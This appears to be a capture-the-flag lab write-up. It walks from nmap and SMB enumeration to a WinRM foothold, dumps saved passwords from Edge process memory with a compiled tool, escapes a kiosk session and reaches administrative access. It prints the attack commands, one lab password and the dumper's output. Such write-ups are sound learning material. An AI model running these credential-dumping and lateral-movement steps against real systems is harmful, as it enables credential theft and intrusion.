# Edge Lab

## Overview

This writeup follows the path from initial service and share enumeration to a foothold as `jmorris`, credential discovery from Microsoft Edge, access to the kiosk session, and administrative access through `svc_vdi_mgmt`.

## 1. Initial Enumeration

Started with a service and OS detection scan:

```bash
nmap -sV -O -sS 10.0.27.85
```

![Nmap scan results](./nmap-1.png)

![Additional Nmap results](./nmap-2.png)

Enumerated the available SMB shares:

```bash
smbclient //10.0.27.85/VantaraOps -U jmorris
```

![SMB enumeration](./smb-1.png)

![SMB share contents](./smb-2.png)

## 2. Initial Access as jmorris

Used the available credentials to connect over WinRM:

```bash
evil-winrm -i 10.0.27.85 -u jmorris -p 'Fabricat!on2024’
```

![jmorris WinRM session](./jmorris-winrm-1.png)

After enumerating the `jmorris` account, it was clear there was no direct access to the internal network. The account could only connect to the VantaraOps machine over WinRM, so I looked for other useful user data on the host.

The kiosk account had a PowerShell script, but it appeared to be limited to launching the portal:

![Kiosk PowerShell script](./kiosk_script.png)

There aint much to do since we do not have access to DC and from the inital creds we can only winrm to VantaraOps machine, maybe it could be something related to Edge (because of the challenge name), as there are not much options left so kind of my last hope.

![Edge enumeration](./edge-enum.png)

## 3. Extracting Credentials from Edge

I found a tool that can extract credentials from Microsoft Edge process memory:

- [Microsoft Edge to stop loading cleartext passwords in memory on startup](https://www.bleepingcomputer.com/news/microsoft/microsoft-edge-to-stop-loading-cleartext-passwords-in-memory-on-startup/)
- [EdgeSavedPasswordsDumper](https://github.com/L1v1ng0ffTh3L4N/EdgeSavedPasswordsDumper/tree/main/EdgeSavedPasswordsDumper)

Compiled the C++ source:

```bash
x86_64-w64-mingw32-g++ edgeSnapper.cpp -o edgeSnapper.exe -static -static-libgcc -static-libstdc++ -ldbghelp -lpsapi
```

![Compiled EdgeSnapper executable](./edge-snapper-complied.png)

The first upload to the `jmorris` user directory did not appear to work, possibly because of Defender:

![EdgeSnapper upload attempt that did not work](./jmorris-edge-snapper%20not%20working.png)

I tried the `jmorris.EC2AMAZ-RF8VAN5` user directory instead. The executable uploaded successfully and ran there:

![Successful EdgeSnapper upload](./jmorris-edge-snapper%20success.png)

The tool found saved credentials for several accounts, including `svc_vdi`. Passwords are redacted:

```powershell
C:\Users\jmorris.EC2AMAZ-RF8VAN5\Documents> ./edgeSnapper.exe
[*] Scanning processes for msedge.exe
[+] Found msedge.exe at PID 752

[*] Creating handle to process 752
[+] Handle to process acquired!

[*] Attempting Process Snapshot...
[+] Process successfully Snapshotted!

[*] Scanning frozen snapshot regions...
------------------------------------------
Username/eMail: sburns
Password:       [REDACTED]
------------------------------------------
Username/eMail: jmorris
Password:       [REDACTED]
------------------------------------------
Username/eMail: jmorris
Password:       [REDACTED]
------------------------------------------
Username/eMail: jmorris
Password:       [REDACTED]
------------------------------------------
Username/eMail: svc_vdi
Password:       [REDACTED]
```

## 4. Accessing the Kiosk Session

The `svc_vdi` credentials provided a path to the kiosk environment. Evil-WinRM did not work with this account, so I connected using RDP:

```bash
xfreerdp /v:10.0.27.85 /u:svc_vdi /p:[REDACTED]
```

![Authenticated to plant operations](./plant_operation_auth.png)

The account opened a restricted plant-operations interface. I explored the control panel, but there was no obvious way to exit the portal:

![Plant operations control panel](./control%20panel.png)

## 5. Browsing the Host Filesystem

The kiosk script was still running, so I looked for a way to open a browser from the portal. A URL in the control panel redirected to one:

![URL in the control panel](./url%20in%20control%20panel.png)

![Browser access from the kiosk](./access%20to%20browser.png)

The browser provided a way to browse files on the machine. I explored the filesystem and found a `putty.conf` file:

![Browsing the C drive](./c%20drive%20on%20browser.png)

![PuTTY configuration file](./putty.conf.png)

The configuration contained connection details for `svc_vdi_mgmt`, including a password. The password is redacted below:

```powershell
$session = "VDI-MGMT"

New-Item -Path "HKCU:\Software\SimonTatham\PuTTY\Sessions\$session" -Force | Out-Null

Set-ItemProperty -Path "HKCU:\Software\SimonTatham\PuTTY\Sessions\$session" -Name HostName     -Value "10.10.10.25"
Set-ItemProperty -Path "HKCU:\Software\SimonTatham\PuTTY\Sessions\$session" -Name Protocol     -Value "ssh"
Set-ItemProperty -Path "HKCU:\Software\SimonTatham\PuTTY\Sessions\$session" -Name PortNumber   -Value 22
Set-ItemProperty -Path "HKCU:\Software\SimonTatham\PuTTY\Sessions\$session" -Name UserName     -Value "svc_vdi_mgmt"
Set-ItemProperty -Path "HKCU:\Software\SimonTatham\PuTTY\Sessions\$session" -Name TerminalType -Value "xterm"
Set-ItemProperty -Path "HKCU:\Software\SimonTatham\PuTTY\Sessions\$session" -Name Compression  -Value 1
Set-ItemProperty -Path "HKCU:\Software\SimonTatham\PuTTY\Sessions\$session" -Name TryAgent     -Value 1
Set-ItemProperty -Path "HKCU:\Software\SimonTatham\PuTTY\Sessions\$session" -Name PingInterval -Value 30
Set-ItemProperty -Path "HKCU:\Software\SimonTatham\PuTTY\Sessions\$session" -Name Password     -Value [REDACTED]

Write-Host "PuTTY session '$session' created."
```

## 6. Administrative Access and Flag

Used the recovered credentials to establish another WinRM session:

```bash
evil-winrm -i 10.0.27.85 -u svc_vdi_mgmt -p [REDACTED]
```

Enumeration showed that `svc_vdi_mgmt` had administrative privileges:

![svc_vdi_mgmt administrative privileges](./svc_vdi%20admin%20privs.png)

The final flag was in the Administrator user's directory:

![Final flag](./final%20flag.png)
